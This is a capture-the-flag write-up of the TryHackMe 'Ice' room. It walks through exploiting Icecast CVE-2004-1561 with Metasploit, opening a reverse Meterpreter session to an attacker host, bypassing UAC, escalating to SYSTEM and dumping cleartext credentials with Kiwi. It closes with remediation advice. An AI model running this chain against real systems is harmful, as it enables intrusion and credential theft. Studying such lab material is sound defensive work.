# TryHackMe — Ice

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Easy |
| **OS** | Windows 7 Professional SP1 |
| **Date** | 2026-12-03 |
| **Skills** | Service version research, Icecast RCE (CVE-2004-1561), Metasploit local exploit suggester, UAC bypass, token privileges, process migration, credential dumping with Kiwi/Mimikatz |

> Passwords and hashes are redacted, following TryHackMe's write-up guidelines.
> This room is question-based and has no flag files.

## Summary

1. The host runs **Icecast**, the only third-party software on an otherwise stock Windows 7 box, on port 8000.
2. Icecast 2.0.1 on Win32 has a header-overwrite remote code execution flaw, **CVE-2004-1561**, exploitable without authentication. It gives a shell as the local user **Dark**.
3. Dark turns out to be a member of **Administrators** but is running with a UAC-filtered token. A UAC bypass returns the full token, taking the account from 5 privileges to 23.
4. With `SeImpersonatePrivilege` now present, `getsystem` escalates to **NT AUTHORITY\SYSTEM** via named pipe impersonation.
5. Migrating into `spoolsv.exe` and loading **Kiwi** (Mimikatz) recovers Dark's password in cleartext from LSASS memory.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -oN ports.txt <TARGET>
```

```
Not shown: 65524 closed tcp ports (reset)
PORT      STATE SERVICE
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
5357/tcp  open  wsdapi
8000/tcp  open  http-alt
49152/tcp open  unknown
49153/tcp open  unknown
49154/tcp open  unknown
49160/tcp open  unknown
49183/tcp open  unknown
49184/tcp open  unknown
```

Worth noting the difference from a firewalled host: the other 65524 ports come back **`closed (reset)`**, not `filtered`. The machine is actively refusing connections rather than dropping the packets silently, which means no firewall is filtering and the port list can be trusted as complete.

```bash
sudo nmap -p 135,139,445,5357,8000,49152,49153,49154,49160,49183,49184 -sV -sC -oN serveis.txt <TARGET>
```

```
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Windows 7 Professional 7601 Service Pack 1 (workgroup: WORKGROUP)
5357/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Service Unavailable
8000/tcp  open  http         Icecast streaming media server
49152-49184/tcp open msrpc   Microsoft Windows RPC
Service Info: Host: DARK-PC; OS: Windows
```

Unlike the previous Windows box I did, nmap identified every high port here as `msrpc`. They are the standard dynamic RPC range and not a way in. Checking rather than assuming is the point: on the previous machine the equivalent ports came back `unknown` and one of them was the entire foothold.

**Ten of the eleven services are Microsoft components — pieces of Windows itself. One is not.** `Icecast` on port 8000 is the only third-party product installed, which makes it the obvious target.

## 2. SMB: ruled out

```bash
smbclient -L //<TARGET> -N
```

```
Anonymous login successful

        Sharename       Type      Comment
        ---------       ----      -------
```

The anonymous session is accepted but the share list comes back **empty**. To confirm that this was not a limitation of `smbclient`:

```bash
enum4linux -a <TARGET>
```

```
[+] Server <TARGET> allows sessions using username '', password ''
do_cmd: Could not initialise lsarpc. Error was NT_STATUS_ACCESS_DENIED
[E] Couldn't find users using enumdomusers: NT_STATUS_ACCESS_DENIED
[E] Couldn't get SID: NT_STATUS_ACCESS_DENIED.  RID cycling not possible.
do_cmd: Could not initialise spoolss. Error was NT_STATUS_ACCESS_DENIED
```

A null session connects, and then every single query is refused: no shares, no users, no RID cycling, no password policy. SMB gives nothing without credentials. Ten minutes well spent, because the dead end is now evidenced instead of assumed.

**Dead end:** my first instinct was to start guessing common share names, on the theory that a share can be hidden from enumeration and still be reachable. The technique is real, but with a successful anonymous login returning zero entries it is low-yield, and blind guessing is exactly the kind of rabbit hole that eats an evening. I gave it a ten-minute cap and moved on when it produced nothing.

## 3. Identifying the Icecast version

Port 8000 in a browser returns a single line:

```
The source you requested could not be found.
```

That is a missing-mountpoint error, not an error page with a version banner. Next, the HTTP response headers:

```bash
curl -I http://<TARGET>:8000
```

```
curl: (52) Empty reply from server
```

`-I` sends a **HEAD** request, asking for headers without a body. This server does not answer HEAD properly and closes the connection. A normal GET with headers shown (`-i`, lowercase) works:

```bash
curl -i http://<TARGET>:8000
```

```
HTTP/1.0 404 File Not Found
Content-Type: text/html

<b>The source you requested could not be found.</b>
```

`HTTP/1.0` is the **protocol** version, not the product version — a distinction worth being careful about. More importantly, there is **no `Server:` header at all**, so the version is not exposed here.

```bash
gobuster dir -u http://<TARGET>:8000 -w /usr/share/wordlists/dirb/common.txt -o web8000.txt
```

```
Progress: 3818 / 4613 (82.77%)[ERROR] error on word suche: connection refused
[ERROR] error on word suffix: connection refused
...
```

Zero results, and the service started **refusing connections** partway through. Ten threads was enough to overwhelm a 2004-era daemon. If you retry this, drop to `-t 5`; hammering a fragile service can take it down and cost you the box.

So the exact version never surfaced. That happens, and the work continues without it.

## 4. Choosing the exploit

```bash
searchsploit icecast
```

```
Icecast 1.1.x/1.3.x - Directory Traversal                          | multiple/remote/20972.txt
Icecast 1.1.x/1.3.x - Slash File Name Denial of Service            | multiple/dos/20973.txt
Icecast 1.3.7/1.3.8 - 'print_client()' Format String               | windows/remote/20582.c
Icecast 1.x - AVLLib Buffer Overflow                               | unix/remote/21363.c
Icecast 2.0.1 (Win32) - Remote Code Execution (1)                  | windows/remote/568.c
Icecast 2.0.1 (Win32) - Remote Code Execution (2)                  | windows/remote/573.c
Icecast 2.0.1 (Windows x86) - Header Overwrite (Metasploit)        | windows_x86/remote/16763.rb
Icecast 2.x - XSL Parser Multiple Vulnerabilities                  | multiple/remote/25238.txt
icecast server 1.3.12 - Directory Traversal Information Disclosure | linux/remote/21602.txt
```

Nine candidates across four version branches and three platforms. Narrowing them is a two-step filter.

**First filter — platform and effect.** Keep only the ones that are for Windows *and* give code execution, discarding the denial of service and the Linux/Unix entries:

```
Icecast 2.0.1 (Win32) - Remote Code Execution (1)            | windows/remote/568.c
Icecast 2.0.1 (Win32) - Remote Code Execution (2)            | windows/remote/573.c
Icecast 2.0.1 (Windows x86) - Header Overwrite (Metasploit)  | windows_x86/remote/16763.rb
Icecast 2.x - XSL Parser Multiple Vulnerabilities            | multiple/remote/25238.txt
```

**Second filter — the file extension, which tells you what you actually get:**

| Extension | What it is | Cost to use |
|---|---|---|
| `.c` | C source | must be cross-compiled for Windows from Kali |
| `.txt` | an advisory | usually no working exploit, just a description |
| `.rb` | a Metasploit module | runnable immediately |

That leaves `16763.rb`, the header overwrite module.

Two independent facts later supported the 2.0.1 guess: the installation directory's binaries are all dated **2004**, and the module's own `check` succeeded against the target.

### The CVE

With the module selected in msfconsole, `info` prints the references — more reliable than searching the web:

```
msf exploit(windows/http/icecast_header) > info
```

**CVE-2004-1561.** CVSS **v2** only, because v3 did not exist until 2015:

| Metric | Value |
|---|---|
| Base score | 7.5 (High) |
| Vector | `AV:N/AC:L/Au:N/C:P/I:P/A:P` |
| Impact subscore | 6.4 |
| Exploitability subscore | 10.0 |

The exploitability subscore is the maximum, 10.0, because the attack is over the network, of low complexity, and requires no authentication. That combination is why a 2004 bug is still worth taking seriously in 2026.

## 5. Foothold

```
msf6 > use exploit/windows/http/icecast_header
msf6 exploit(windows/http/icecast_header) > set RHOSTS <TARGET>
msf6 exploit(windows/http/icecast_header) > set LHOST <ATTACKER_IP>
msf6 exploit(windows/http/icecast_header) > run
```

```
meterpreter > getuid
Server username: Dark-PC\Dark
```

```
meterpreter > sysinfo
Computer        : DARK-PC
OS              : Windows 7 (6.1 Build 7601, Service Pack 1).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Meterpreter     : x86/windows
```

Build **7601**. Note the mismatch that matters later: the OS is **x64** but the Meterpreter session is **x86**, because Icecast is a 32-bit process. Some modules fail on that difference, and reading another process's memory requires matching architectures.

## 6. Privilege escalation

### Enumerate the token first

```
meterpreter > getprivs
SeChangeNotifyPrivilege
SeIncreaseWorkingSetPrivilege
SeShutdownPrivilege
SeTimeZonePrivilege
SeUndockPrivilege
```

Five privileges, all of which any ordinary Windows user holds. No `SeImpersonatePrivilege`, so the service-account route that works on an IIS application pool does not apply here. This is a real user, not a service identity.

### Local exploit suggester

```
meterpreter > background
msf6 > use post/multi/recon/local_exploit_suggester
msf6 post(multi/recon/local_exploit_suggester) > set SESSION 1
msf6 post(multi/recon/local_exploit_suggester) > run
```

```
[*] 267 exploit checks are being tried...
[+] exploit/windows/local/bypassuac_comhijack: The target appears to be vulnerable.
[+] exploit/windows/local/bypassuac_eventvwr: The target appears to be vulnerable.
[+] exploit/windows/local/cve_2020_0787_bits_arbitrary_file_move: ...could not be validated.
[+] exploit/windows/local/ikeext_service: The target appears to be vulnerable.
[+] exploit/windows/local/ms10_092_schelevator: ...could not be validated.
[+] exploit/windows/local/ms13_053_schlamperei: The target appears to be vulnerable.
[+] exploit/windows/local/ms13_081_track_popup_menu: The target appears to be vulnerable.
[+] exploit/windows/local/ms14_058_track_popup_menu: The target appears to be vulnerable.
[+] exploit/windows/local/ms15_051_client_copy_image: The target appears to be vulnerable.
[+] exploit/windows/local/ntusermndragover: The target appears to be vulnerable.
[+] exploit/windows/local/ppr_flatten_rec: The target appears to be vulnerable.
[+] exploit/windows/local/tokenmagic: The target appears to be vulnerable.
[+] exploit/windows/persistence/bits: The target is vulnerable.
```

Thirteen candidates. "Appears to be vulnerable" is the output of the module's own `check` routine, not a guarantee — and several entries openly say they could not be validated. The list is a shortlist to test, not a list of working exploits.

> Note for anyone following the room: the suggester's output depends on your Metasploit version. The room's stored answer for "the first returned exploit" predates `bypassuac_comhijack` being added, and expects `bypassuac_eventvwr`. Worth knowing before you assume you made a mistake.

### UAC bypass

**UAC** (User Account Control) is the piece with no direct Linux equivalent. Even when an account belongs to Administrators, its processes run with a *filtered* token that has the administrative privileges stripped out; they are only granted after the user clicks through the consent prompt. A UAC bypass obtains the full token without any prompt being shown.

The consequence is that these modules only work if the account is **already** in Administrators. Against a plain user they do nothing.

```
msf6 > use exploit/windows/local/bypassuac_eventvwr
msf6 exploit(windows/local/bypassuac_eventvwr) > show options
```

```
   LHOST     10.0.2.15        yes       The listen address
```

**Dead end:** Metasploit auto-populated `LHOST` with `10.0.2.15`, the VirtualBox NAT interface of my own Kali VM, because that is the first interface it found. The target cannot route to that address, so the callback would never have arrived. Always check `LHOST` against `ip a show tun0` before running anything — the tool guessing wrong looks exactly like the exploit failing.

```
msf6 exploit(windows/local/bypassuac_eventvwr) > set LHOST <ATTACKER_IP>
msf6 exploit(windows/local/bypassuac_eventvwr) > set SESSION 1
msf6 exploit(windows/local/bypassuac_eventvwr) > run
```

```
[*] UAC is Enabled, checking level...
[+] Part of Administrators group! Continuing...
[+] UAC is set to Default
[+] BypassUAC can bypass this setting, continuing...
[*] Executing payload: C:\Windows\SysWOW64\eventvwr.exe
[*] Meterpreter session 2 opened
```

```
meterpreter > getuid
Server username: Dark-PC\Dark
```

The username is unchanged, and that is expected: a UAC bypass does not switch accounts, it unlocks the token of the account you already have. The proof is in the privileges:

```
meterpreter > getprivs
SeBackupPrivilege              SeManageVolumePrivilege
SeChangeNotifyPrivilege        SeProfileSingleProcessPrivilege
SeCreateGlobalPrivilege        SeRemoteShutdownPrivilege
SeCreatePagefilePrivilege      SeRestorePrivilege
SeCreateSymbolicLinkPrivilege  SeSecurityPrivilege
SeDebugPrivilege               SeShutdownPrivilege
SeImpersonatePrivilege         SeSystemEnvironmentPrivilege
SeIncreaseBasePriorityPrivilege SeSystemProfilePrivilege
SeIncreaseQuotaPrivilege       SeSystemtimePrivilege
SeIncreaseWorkingSetPrivilege  SeTakeOwnershipPrivilege
SeLoadDriverPrivilege          SeTimeZonePrivilege
SeUndockPrivilege
```

Five privileges became twenty-three, including `SeDebugPrivilege`, `SeTakeOwnershipPrivilege` and — now present — `SeImpersonatePrivilege`.

### SYSTEM

```
meterpreter > getsystem
...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

**Named pipe impersonation** is the same primitive that PrintSpoofer uses on a service account: `SeImpersonatePrivilege` plus a named pipe that a privileged process connects to. Two very different machines, the same underlying technique — Metasploit just packages it into one command once the privilege is there.

## 7. Credential dumping

To read credentials out of `lsass.exe`, the reading process has to match it in **architecture** and **permissions**. The Meterpreter session is x86 and lsass is x64, so a migration is needed. `spoolsv.exe`, the print spooler, is a good host: it is x64, runs with the same permissions, and Windows restarts it automatically if it crashes.

```
meterpreter > migrate -N spoolsv.exe
meterpreter > load kiwi
meterpreter > creds_all
```

```
msv credentials
Username  Domain   LM          NTLM        SHA1
Dark      Dark-PC  <redacted>  <redacted>  <redacted>

wdigest credentials
Username  Domain     Password
DARK-PC$  WORKGROUP  (null)
Dark      Dark-PC    <redacted>

tspkg credentials
Dark      Dark-PC    <redacted>

kerberos credentials
Dark      Dark-PC    <redacted>
```

The password comes back in **cleartext**, not just as a hash. That is specific to this era of Windows: **WDigest**, a legacy authentication protocol, needed the plaintext password in memory and kept it there for every logged-on user. Microsoft disabled WDigest credential caching by default from Windows 8.1 and Server 2012 R2 onward, and backported the option to Windows 7. On a modern, patched host this dump would return NTLM hashes only.

Also relevant to why any of this worked unimpeded: Windows Defender and the firewall are both disabled on this box.

### Other Meterpreter and Kiwi commands the room covers

| Command | What it does |
|---|---|
| `hashdump` | dumps every password hash on the system |
| `screenshare` | streams the user's desktop live |
| `record_mic` | records from an attached microphone |
| `timestomp` | alters file timestamps |
| `golden_ticket_create` | forges a Kerberos ticket-granting ticket |

Two caveats worth stating rather than listing blindly. **`timestomp` destroys evidence**: on a real engagement it falsifies the timeline the defending team needs to reconstruct the test, and doing it without written authorisation puts you outside your scope. **`golden_ticket_create` does not apply here** — it is a domain-level persistence technique against Active Directory, and this machine is in a workgroup.

## Attack chain

```
nmap -p- → 11 ports; only non-Microsoft service = Icecast on 8000
         → SMB enumerated and ruled out (null session connects, everything ACCESS_DENIED)
         → version not exposed (no Server header, gobuster empty)
         → searchsploit icecast → filter by platform + effect → filter by file type
         → exploit/windows/http/icecast_header (CVE-2004-1561) → Dark-PC\Dark
         → getprivs: 5 routine privileges, no SeImpersonate
         → local_exploit_suggester → bypassuac_eventvwr
         → Dark is in Administrators → full token: 23 privileges
         → getsystem (named pipe impersonation) → NT AUTHORITY\SYSTEM
         → migrate -N spoolsv.exe (x64, matches lsass) → load kiwi → creds_all
         → Dark's password in cleartext from WDigest
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| Icecast 2.0.1 from 2004, unpatched, reachable without authentication | Update it. A 22-year-old network-facing daemon has no defensible place on a live host |
| A streaming server exposed on an endpoint that has no reason to stream | Remove software that serves no purpose; every service is attack surface |
| A standard user account sitting in the local Administrators group | Separate daily-use accounts from administrative ones |
| UAC at the Default level, which is bypassable | Set UAC to "Always notify"; Default auto-elevates signed Windows binaries, which is precisely what the bypass abuses |
| WDigest caching cleartext passwords in LSASS memory | Set `UseLogonCredential` to `0`; enable LSA Protection (RunAsPPL) and Credential Guard where the platform supports it |
| Windows Defender and the firewall both disabled | Re-enable both. Neither would have stopped the initial RCE, but both would have raised noise during escalation |
| Windows 7, out of support since January 2020 | Migrate off it. No amount of configuration fixes an unsupported kernel |

## Lessons learned

- **`closed (reset)` and `filtered` mean different things.** Reset is the host actively refusing; filtered is something dropping the packet. The first tells you the port list is honest.
- **On a stock Windows host, find the service that is not a Microsoft component.** Here ten of eleven were parts of Windows and the eleventh was the whole machine.
- **Rule out a path with evidence, and time-box it.** The null session connected, which was promising, and then refused every query. Ten minutes to know for certain, rather than an assumption either way.
- **`searchsploit` takes a product name, not a service banner.** Searching the OS string from an SMB banner returns nothing; searching one word, the product, returns everything.
- **`curl -I` sends HEAD and `curl -i` sends GET with headers shown.** Some servers refuse HEAD outright.
- **`HTTP/1.0` is the protocol version, not the software version.**
- **You will not always get the exact version.** Filter the candidates by platform, then by effect, then by what the file format actually gives you.
- **Metasploit guesses `LHOST` from the first interface it sees, and it guesses wrong on a VPN.** Check it before every run.
- **`RHOST` is remote (the target), `LHOST` is local (you).** Always from your own point of view.
- **A UAC bypass does not change your username.** Verify it with `getprivs`, not `getuid`.
- **`SeImpersonatePrivilege` plus a named pipe is the same primitive** whether you reach it via PrintSpoofer on a service account or via `getsystem` after a UAC bypass.
- **Architecture matters when reading another process's memory.** x86 Meterpreter cannot read x64 LSASS; migrate into a matching process first.
- **Cleartext passwords from WDigest are a Windows 7-era artefact.** On a modern host, expect hashes.
- **Anti-forensics commands like `timestomp` need explicit written authorisation.** Being able to run something is not permission to run it.
